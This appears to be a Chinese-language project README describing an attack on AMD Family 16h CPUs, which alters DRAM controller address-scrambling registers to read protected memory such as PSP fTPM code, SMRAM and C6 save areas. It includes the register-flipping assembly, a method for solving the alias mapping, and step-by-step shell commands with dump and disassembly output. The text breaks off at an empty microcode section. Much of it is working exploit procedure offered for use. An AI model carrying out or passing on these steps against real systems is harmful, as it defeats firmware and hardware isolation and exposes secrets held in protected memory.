# xoreaxeaxeax/skitter-creek-bath-salts：利用 DRAM 地址加扰解锁 CPU 上的 _一切_

> _利用 DRAM 地址加扰解锁 CPU 上的 **一切** ——PSP、C6、微码、SMM，还有规格书里没写的所有东西。_

`&x == &x`。

通常如此。

![理顺纠缠成团的 DRAM 地址](articles/a24/images/a24-001.gif)

只要在 DRAM 控制器上动点手脚，你就能让一个地址指向内存中的任意位置。`skitter-creek-bath-salts` 从内存层次结构的最底层入手，改写物理地址到 DRAM 的映射关系。这样一来，整个平台的内存布局就被打乱了，连内核都看不见的那些 DRAM 受保护预留区也随之暴露。地址转换一旦失效，建立在它之上的安全原语也会跟着失效，我们就这样解锁了 _一切_。

* * *

## 速览

-   
-   
-   
-   

* * *

## 目标平台

本项目在 **AMD Family 16h CPU** 上开发和测试。在这一代 CPU 的数据手册里，还能查到 DRAM 控制器的地址转换寄存器，也能看出这些寄存器无法锁定。16h 是最后一代有这些记载的 CPU，从 17h 开始，手册干脆把这些信息省略了。不同代际、不同架构下，都大同小异，底层的变换甚至也适用于 ARM、RISC-V 等架构。`skitter-creek-bath-salts` 向我们展示的。

* * *

## `*p` 的漫长旅程

> _一路往下走，路还长着呢。_

内存的抽象层次多得近乎荒唐。代码执行 `*p` 解引用操作时，看起来像是在访问 DRAM 中地址为 `p` 的位置。其实远没这么直接。`p` 是个虚拟地址，哪怕只想碰到 DRAM 里的一个比特，也得先闯过下面这重重关卡。

```
         ── CPU core / MMU ─────────────────────────────────────────────────
       ┌─ VA                                                  ← 64-bit virtual address from load/store
       │
       └> canonical-form check ──────────────────────┐        ← bits [63:48] sign-extend from bit 47
       ┌─ segment base add <─────────────────────────┘        ← FS.base / GS.base (MSR_FS_BASE, MSR_GS_BASE)
       │
       └> TLB probe ─────────────────────────────────┐        ← tagged by PCID (host) / VPID (guest)
              hit  → physical address k              │
              miss → engage hardware page walker     │
       ┌─ page walk (from CR3) <─────────────────────┘        ← walked only on TLB miss
       │      PML5[VA 56:48]                                  ← only if CR4.LA57
       │      PML4[VA 47:39]
       │      PDPT[VA 38:30]                                  ← 1 GiB leaf possible
       │      PD  [VA 29:21]                                  ← 2 MiB leaf possible
       │      PT  [VA 20:12]
       │      PTE                                             ← R/W · U/S · NX · A/D · PAT · PCD · PWT · G
       │
       └> per-level checks ──────────────────────────┐        ← evaluated at every level of the walk
              privilege (U/S)                        │        ← CPL vs PTE.U/S
              write    (R/W)                         │        ← + CR0.WP
              execute  (NX)                          │        ← EFER.NXE
              SMEP / SMAP                            │        ← CR4.SMEP · CR4.SMAP · EFLAGS.AC
              protection keys                        │        ← PKRU (user) · IA32_PKRS (supervisor)
       ┌─ A/D bit update <───────────────────────────┘        ← locked RMW on PTE
       │
       └> if guest: EPT / NPT re-walk ───────────────┐        ← each guest-PA above re-walked
              EPT-PML4 → EPT-PDPT → EPT-PD → EPT-PT  │        ← + EPT memory-type override
              ⇒ ~5× walks per single guest walk      │
       ┌─ TLB shootdown IPIs <───────────────────────┘        ← invlpg broadcast to peer vCPUs
       │
       │ ── IOMMU  (chipset / I/O fabric) ──────────────────────────────────
       │
       └> if device-initiated, IOMMU page walk ──────┐        ← VT-d / AMD-Vi: device-ID → domain → tables
                                                     │
       ┌──  **physical address k** <─────────────────┘
       │
       │ ── CPU core / MMU — memory-type resolution ────────────────────────
       │
       └> MTRR range match ──────────────────────────┐        ← IA32_MTRR_DEF_TYPE + fixed/variable MTRRs
       ┌─ PAT entry select <─────────────────────────┘        ← IA32_PAT[ PTE.PAT:PCD:PWT ]
       │
       └> effective memory type ─────────────────────┐        ← { WB, WT, WC, WP, UC-, UC }
                                                     │
         ── CPU uncore — caches & coherence ────────────────────────────────
                                                     │
       ┌─ L1-D probe <───────────────────────────────┘        ← VIPT, per-core
       │
       └> L2 probe ──────────────────────────────────┐        ← per-core / per-CCX
       ┌─ LLC probe + directory consult <────────────┘        ← shared, sliced
       │
       └> snoop / coherence ─────────────────────────┐        ← MESI / MOESI broadcast
              intra-socket                           │        ← broadcast to peer cores
              inter-socket                           │        ← QPI · UPI · Infinity Fabric · CXL.cache
              home-node directory response           │        ← data | intervention | abort
                                                     │
         ── system data fabric / interconnect ──────────────────────────────
                                                     │
       ┌─ if MMIO range or sub-4 GiB MMIO hole <─────┘        ← uncore/data fabric posted/non-posted txn
       │      → device BAR; done
       │
       └> else DRAM-bound: data fabric / mesh ───────┐        ← AMD DF · Intel mesh-or-ring uncore
                                                     │
  ┏━━      ── MCT / IMC (memory controller) ────────────────────────────────
W ┃    ┌─ DRAM hole remap <──────────────────────────┘        ← high-memory remap above TOM
E ┃    │
  ┃    └> memory-region exclusion remap ─────────────┐        ← reserved / protected ranges
  ┃    ┌─ channel interleave hash <──────────────────┘        ← XOR of selected PA bits → channel
A ┃    │
R ┃    └> rank interleave hash ──────────────────────┐        ← XOR of selected PA bits → rank
E ┃    ┌─ bank interleave hash <─────────────────────┘        ← XOR of selected PA bits → bank
  ┃    │
  ┃    └> bank swizzle / XOR scramble ───────────────┐        ← vendor- and BIOS-configurable
H ┃    ┌─ chip-select normalize (DCT) <──────────────┘        ← per-rank CS line
E ┃    │      rank → CS map
R ┃    │
E ┃    └> sub-channel select ────────────────────────┐        ← DDR5 / LPDDR5 only
  ┗━━                                                │
                                                     │
          DRAM coordinates <─────────────────────────┘        ← bank group · bank · row (RAS) · column (CAS)
```

本项目操作的是 `*p` 流水线最深处的 MCT/DCT 层。在这里，来自数据互连（Data Fabric）或互连网络的物理地址进入内存控制器，经过最后一次改写，变成直接发给 DIMM 的原始 DRAM 坐标。

* * *

## 把 DRAM 搅成一团意面

> 说到底，物理地址也就是个建议。

```assembly
xor dword [0xf80c2094], 0x00400000
```

这就是漏洞利用的全过程。就这一条指令。

只要翻转 DRAM 控制器里的一个比特，就能改变 `*p` 流水线最底层的映射。一次访问还没完成，原本位于 `&x` 的数据就已经跑到别处去了。转眼间，`&x != &x`。CPU、固件、Uncore 和芯片组用来隔离受保护内存的所有机制都位于内存控制器之上，谁也看不到底下发生了什么。这些屏障守着的是物理地址，管不到 DRAM 坐标。把坐标重新排列一遍，上面的屏障根本察觉不到。

不过，改动 DRAM 映射很容易。上面翻转的那个比特是 DCT 的 bank-swizzle-mode 位。控制最后一层地址重映射的位有几十个，它只是其中之一。只要拨弄一下这些位，就能让建立在上面的一切轰然倒塌。真正的难题在于，底下整个系统的内存都被打乱了，怎么才能让平台继续运行？

诀窍就是手要快，而且 _别碰 DRAM_。暂停所有应用处理器（AP），预先填充 TLB，预热缓存，禁用中断，将目标缓存行刷出缓存，串行化内存访问，然后祈祷 CPU 已经预取了接下来要执行的指令。再改写 MCT/DCT 的映射，把 DRAM 搅成一团意面，从受保护区域抓取一些数据，恢复原来的映射，再次串行化内存访问，启用中断，让各个 AP 恢复运行，平台就回到正常状态了。

```assembly
mov eax, [0xf80c2094]          ; prime mmio TLB
mov eax, [0x6f800000]          ; prime target TLB
pushf                          ; preserve flags
cli                            ; interrupts off
clflush [0x6f800000]           ; evict the target, force the dram read
mfence                         ; barrier - no coherent world dram access
lfence                         ;   reordered into spaghettified view
xor dword [0xf80c2094], 1<<22  ; flip dct swizzle → spaghettify dram
mov ebx, [0x6f800000]          ; fetch target in spaghettified view
xor dword [0xf80c2094], 1<<22  ; restore dct swizzle → unscramble
mfence                         ; barrier - no spaghettified dram access
lfence                         ;   reordered into coherent world view
popf                           ; interrupts back on
```

只要仔细设置分页、缓存状态、线程和 TLB，就能在 C 代码里实现地址加扰。下面的动图展示了 `*p` 流水线如何崩溃，以及当 `&x != &x` 突然成立时，平台看到的内存布局会乱成什么样。

![操纵 &x](articles/a24/images/a24-002.gif)

这样一来，我们就能改写映射，再把它恢复原样，不留一丝痕迹。现在只差弄清楚一件事——我们到底把映射改成了什么样？

* * *

## 解锁 _一切_

> 有台计算器，就能访问平台上每一块受保护的内存。

用上面的方法，我们可以在系统运行时重新设定 MCT/DCT 的变换规则。只需重排 `*p` 流水线的最底层，就能在上层所有保护机制的眼皮底下打乱内存布局。

但有个难题。虽说只用一条简单的 `xor dword [0xf80c2094], 0x00400000` 就能改写地址转换规则，我们却不知道 MCT/DCT 接下来会采用什么新变换（数据手册在这方面说得不够清楚，给出的异或映射有误，没说明 MMIO 减法步骤的先后顺序，各型号之间的细节也有差异）。不知道这一点，我们就只能把内存打乱，没法再把它还原。

好在 DRAM 控制器的地址变换是 GF(2) 上的线性映射，这意味着只用基础线性代数就能还原打乱后的内存布局。

先看正常情况。对某个物理地址应用 MCT/DCT 默认配置下的正向变换，结果正好指向 DRAM 中的一份秘密数据。

```
    ┌                                 ┐   ┌   ┐     ┌   ┐
    │ 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 1 0 0 1 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 │ · │ 1 │  =  │ 1 │
    │ 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 │   │ 0 │     │ 0 │
    └                                 ┘   └   ┘     └   ┘
                M_firmware               target     secret
```

这就是内存的 _一致_ 视图，`*p` 流水线的最底层完全按预期工作。

现在，在 `*p` 流水线的 MCT/DCT 这一层，用 `xor dword [0xf80c2094], 0x00400000` 改写映射，平台就进入了加扰后的内存视图，里面的地址像意面一样缠成一团。在新的变换下，通过一个 _别名地址_ 就能访问 DRAM 中的同一份秘密数据。

```
    ┌                                 ┐   ┌   ┐     ┌   ┐
    │ 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 1 0 0 1 0 0 1 0 0 │   │ 1 │     │ 0 │
    │ 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 │ · │ 0 │  =  │ 1 │
    │ 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 │   │ 0 │     │ 0 │
    └                                 ┘   └   ┘     └   ┘
                M_attacker                alias     secret
```

有了这个别名地址，我们就能访问同一份秘密数据，而不会触及平台为一致视图设置的各种锁和防护机制。要找出别名地址，就把固件所用哈希函数（一致视图）的正向变换与攻击者所用哈希函数（加扰视图）的逆变换依次复合。得到的转换关系让我们能在 MCT/DCT 采用恶意配置时访问任意秘密数据。

```
    ┌                                 ┐   ┌                                 ┐   ┌   ┐     ┌   ┐
    │ 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 0 1 0 0 1 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 │   │ 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 │   │ 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 │   │ 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 0 1 0 0 0 0 0 1 0 0 0 0 1 │ · │ 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 │ · │ 1 │  =  │ 0 │
    │ 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 │   │ 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 │   │ 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 │   │ 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 │   │ 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 │   │ 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 │   │ 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 │   │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 │   │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 │   │ 0 │     │ 0 │
    └                                 ┘   └                                 ┘   └   ┘     └   ┘
               M_attacker⁻¹                              M_firmware             target    alias
```

唯一的难题是，这些矩阵都是未知的。这意味着我们 _完全不知道_ 内存到底是怎么被打乱的，手头也根本没有能用来访问秘密数据的变换。

```
    ┌                                 ┐   ┌                                 ┐   ┌   ┐     ┌   ┐
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 1 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │ · │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │ · │ 1 │  =  │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 1 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? ? │   │ 0 │     │ ? │
    └                                 ┘   └                                 ┘   └   ┘     └   ┘
               M_attacker⁻¹                              M_firmware             target    alias
```

好在到了这一步，剩下的就只是线性代数了。只要愿意，你完全可以手算出这些变换。或者，用台计算器。

我们用的是 [z3](https://github.com/z3prover/z3)。首先，得给这个 SMT 求解器提供一些约束条件。

从一致视图出发，修改 MCT/DCT 切换到加扰视图，往内存中随机选取的一个地址写入 `0xdeadc0de` 之类的哨兵值，再切回一致视图，扫描内存，看看哨兵值重新出现在什么位置。这样就得到了一对地址（目标地址，别名地址），这条实测数据表明两个物理地址映射到了同一个 DRAM 存储单元。重复这个过程，收集少量数据交给 z3，它就能解出在两种视图之间转换所需的矩阵。矩阵的输入是一致视图中的任意物理地址，输出是它在加扰视图中对应的别名地址。

```
    ┌                                 ┐   ┌   ┐     ┌   ┐
    │ 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 1 0 0 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 1 0 0 1 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 1 0 0 0 0 0 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 1 │
    │ 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 │   │ 0 │     │ 1 │
    │ 0 0 0 0 1 0 0 0 0 0 1 0 0 0 0 1 │ · │ 1 │  =  │ 0 │
    │ 0 0 0 0 0 0 0 0 1 0 0 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 1 0 0 0 0 0 0 0 0 0 │   │ 1 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 │   │ 0 │     │ 0 │
    │ 0 0 0 0 0 0 0 0 0 0 0 0 0 1 0 0 │   │ 0 │     │ 0 │
    └                                 ┘   └   ┘     └   ┘
         M_attacker⁻¹ ∘ M_firmware        target    alias
```

把这些地址对逐一送入 z3，就能实时看到 SMT 求解器如何解开内存加扰的谜题，正如所示。

解出的变换就像一块罗塞塔石碑。一致视图中的任意目标地址都能映射到一个别名地址，通过它就能在加扰视图中访问 DRAM 里的同一位置。要访问任意一块受保护内存，只需从 PSP 私有内存、SMRAM 或 C6 空闲状态保存区中取一个平时碰不到的地址，代入变换，算出它的别名地址。然后用 `xor dword [0xf80c2094], 0x00400000` 改写 DCT 的映射，读写别名地址，再执行一次 `xor` 切换回来。别名地址一路经过 `*p` 流水线，始终不会碰到平台为一致视图设置的任何屏障。于是，DRAM 里的一切都可以自由访问了。

![解锁 DRAM](articles/a24/images/a24-003.gif)

归根结底，PSP 私有内存、SMRAM、C6 空闲状态数据，这些被层层隔离的内容依然存放在原来那些 DRAM 电容里。操作系统和 ring-0 无法访问它们，有时连 CPU 自己也不行。可所有的锁都是围绕内存的一致视图设计的。当加扰视图中的别名地址指向同一个存储单元时，这些锁就完全不起作用了。

翻转 `*p` 流水线最后一层的一个比特，我们就解锁了一切。

* * *

## 快速上手：解锁你的平台安全处理器（Platform Security Processor）

> _给你的 PSP 动点手脚，看看会发生什么。_

fTPM 运行在 PSP 自己的 ARM 核心上，它所在的 DRAM 预留区就在可见内存上界的正上方。用一个操作系统可见的物理地址作为别名，映射到这块区域，就能读出其中的字节，再做反汇编。

```shell
# Bail out early on platforms this was never tested on.
./userspace/platform_check || exit 1

# Resolve the PSP DRAM carveout — sets PSP_BASE / PSP_SIZE (0x7f800000 /
# 0x800000 on the test box). Swap 2x4gb for whichever data/maps/ prefix
# matches your DIMMs; one --map per saved map.
eval "$(sudo ./userspace/dram_carveouts --region psp)"
sudo ./userspace/dram_dump --protected-pa $PSP_BASE --length $PSP_SIZE \
    $(printf -- '--map %s ' data/maps/2x4gb_*.map) > psp.bin

# The PSP is an ARM core, so disassemble as Thumb-2. Carve crAmd_ModExp
# (0x64 bytes at PSP_BASE+0x19d4) straight out of the captured image.
objdump -b binary -m armv7 -M force-thumb --adjust-vma=$PSP_BASE \
    --start-address=$((PSP_BASE + 0x19d4)) \
    --stop-address=$((PSP_BASE + 0x19d4 + 0x64)) \
    -D psp.bin
```

```
; crAmd_ModExp — the fTPM's RSA modular-exponentiation routine, recovered intact
; from the PSP's private DRAM.
7f8019d4:  b5f0       push  {r4, r5, r6, r7, lr}
7f8019d6:  b0e5       sub   sp, #404
7f8019de:  2280       movs  r2, #128                  ; 1024-bit operand
7f8019e4:  f7fe ffef  bl    0x7f8009c6                ; import base (aA)
7f8019ee:  a0eb       adr   r0, 0x7f801d9c            ; "crAmd_ModExp aA failed, status = 0x%x"
7f8019f8:  f7fe ffe5  bl    0x7f8009c6                ; import exponent (aB)
7f801a02:  a0f0       adr   r0, 0x7f801dc4            ; "crAmd_ModExp aB failed status = 0x%x"
7f801a18:  f000 fdd4  bl    0x7f8025c4                ; the modexp itself
7f801a20:  a0f2       adr   r0, 0x7f801dec            ; "crAmd_ModExp failed ret=0x%08x, exit"
7f801a22:  f000 fef5  bl    0x7f802810                ; log error
7f801a2e:  f001 e92a  blx   0x7f802c84                ; export result
7f801a36:  bdf0       pop   {r4, r5, r6, r7, pc}
```

这就是 PSP 的 RSA 引擎。fTPM 每次签名都要用到这里的模幂运算，生成密钥时所做的 Miller-Rabin 检验也一样。我们把它从一块本该由 PSP 独占的内存中完整提取了出来。这块内存在内存控制器处就被隔离了，连 ring-0 都看不到里面的内容。想怎么改就怎么改吧。

* * *

## 快速上手：解锁系统管理模式（System Management Mode）

> _读读 SMM 藏了些什么。_

SMI 处理程序的入口向量位于 `SMBASE + 0x8000`。`SMBASE` 存放在 MSR `0xc0010111` 中。读出它的值，通过别名映射取出相应的字节，再通过管道直接送进反汇编器。

```shell
# Bail out early on platforms this was never tested on.
./userspace/platform_check || exit 1

sudo modprobe msr

# SMBASE is per-core; core 0's lives in MSR 0xc0010111.
SMM_BASE=0x$(sudo rdmsr -p 0 0xc0010111)
SMI_ENTRY=$(( SMM_BASE + 0x8000 ))

# Dump the entry vector through the alias map and disassemble on the fly.
# SMM starts in real mode, so ndisasm gets -b 16. One --map per saved map;
# printf expands the glob into a --map for each (at_swizzle, at_bankswap) combo.
sudo ./userspace/dram_dump --protected-pa $SMI_ENTRY --length 0x40 \
    $(printf -- '--map %s ' data/maps/2x4gb_*.map) | ndisasm -b 16 -
```

```assembly
; SMI entry stub — the first thing a core executes when entering the
; ultra-privileged System Management Mode.
mov si,0x8148           ; SI -> GDT pointer parked at SMBASE+0x8148, just past this stub
o32 lgdt [cs:si]        ; load it (o32 -> full 32-bit base, not real mode's 24-bit form)
mov eax,0x3             ; CR0.PE | CR0.MP
mov cr0,eax             ; flip the core into protected mode
jmp short 0x14          ; near jump to serialize and flush the prefetch queue post-switch
mov ax,0x18             ; GDT selector 0x18 -> flat data segment
mov ss,ax               ; reload SS for protected mode
mov eax,0x6efe2ff8      ; SMM stack top
mov esp,eax             ; install the SMM stack
o32 push byte +0x10     ; far-return frame: CS = code selector 0x10
mov ecx,0xc0010111      ; MSR SMM_BASE
rdmsr                   ; EAX = this core's SMBASE
mov ebx,eax             ; stash SMBASE
add eax,0x803a          ; EAX = SMBASE+0x803a, the 32-bit handler entry
push eax                ; far-return frame: EIP = SMBASE+0x803a
retfd                   ; far-return into 0x10:SMBASE+0x803a — the SMI handler proper
```

这些指令在 CPU 上权限最高的执行环境 ring -2 中运行，芯片组本应禁止读取存放这些指令的那块内存。可一旦我们能直接与 DRAM 控制器打交道，SMRAM 的“锁定”也就成了一句客气的劝告。

把 `2x4gb` 换成 `data/maps/` 中与你安装的 DIMM 匹配的文件名前缀（可用 `sudo dmidecode -t memory` 查看）。如果里面没有对应的内存拓扑，就依次运行 `analysis/gather_aliases.py` 和 `analysis/unspaghettify.py`，自己生成一套映射。

* * *

## 快速上手：解锁 C6 DRAM

> _我不知道这里面有什么，也从没见人讨论过，大概是 CPU 内部寄存器的内容。玩得开心。_

各个核心通过电源门控断电、进入 C6 状态时，都会把自己完整的 x86 架构上下文保存在这里，以备恢复。

```shell
./userspace/platform_check || exit 1

# Resolve the C6 stash — sets CC6_BASE / CC6_SIZE (0x7f000000 / 0x800000 on the
# test box). Each idle core's state lives in a 16 KiB save area; four cores
# here, at CC6_BASE + {0, 0x4000, 0x8000, 0xc000}.
eval "$(sudo ./userspace/dram_carveouts --region cc6)"
sudo ./userspace/dram_dump --protected-pa $CC6_BASE --length 0x10000 \
    $(printf -- '--map %s ' data/maps/2x4gb_*.map) > cc6.bin

# For example, on this platform IA32_APIC_BASE sits at +0x9b8 in each area.
# Read it from all four cores straight out of the stash:
for c in 0 1 2 3; do
    printf 'core %d  ' $c
    hexdump -C -s $(( c*0x4000 + 0x9b8 )) -n 8 cc6.bin | head -1
done
```

```
core 0  000009b8  00 09 e0 fe 00 00 00 00  |........|   <- 0xfee00900  enabled, BSP bit set
core 1  000049b8  00 08 e0 fe 00 00 00 00  |........|   <- 0xfee00800  application processor
core 2  000089b8  00 08 e0 fe 00 00 00 00  |........|   <- 0xfee00800  application processor
core 3  0000c9b8  00 08 e0 fe 00 00 00 00  |........|   <- 0xfee00800  application processor
```

一个核心的 BSP 位为 1，另外三个为 0。引导处理器和它的三个 AP 就这样在空闲时被逮了个正着，寄存器状态一览无余。

继续往下翻，还会找到更多 CPU 寄存器。

| 偏移量 | x86 状态 | 核心 0 的值 |
| --- | --- | --- |
| `+0x8b0` | GS / 每个 CPU 的专属数据区基址 | `0xffff9be4e3600000` |
| `+0x9a0` | CR3（页表根地址） | `0x0fd46000` |
| `+0x9b8` | IA32\_APIC\_BASE | `0xfee00900` |
| `+0xa38` | 可变范围 MTRR（基址/掩码） | `0x6f000000 / …0800` |
| `+0xb10` | 保存的 RIP | `0xffffffff8f3a0029` |

当然，这些寄存器本来就都能从 ring-0 访问。真正 _好玩_ 的是保存在这里的 _其他_ CPU 状态——你可以去拨弄那些连 ring-0 都碰不到的 CPU 内部寄存器。

* * *

## 快速上手：解锁你的 CPU 微码

> _这能出什么岔子呢？_

核心进入 C6 时，存放微码补丁的 RAM（易失性 SRAM）也会随核心的其余部分一同断电。因此，C6 状态保存机制会把已加载的补丁存入 DRAM，等核心唤醒时再重新装入。这份副本在每个保存区内都位于偏移量 `+0x1800` 处。和访问其他任何字节一样，通过别名地址就能访问它。

先取出 CPU 保存在受保护 DRAM 中的微码副本。

```shell
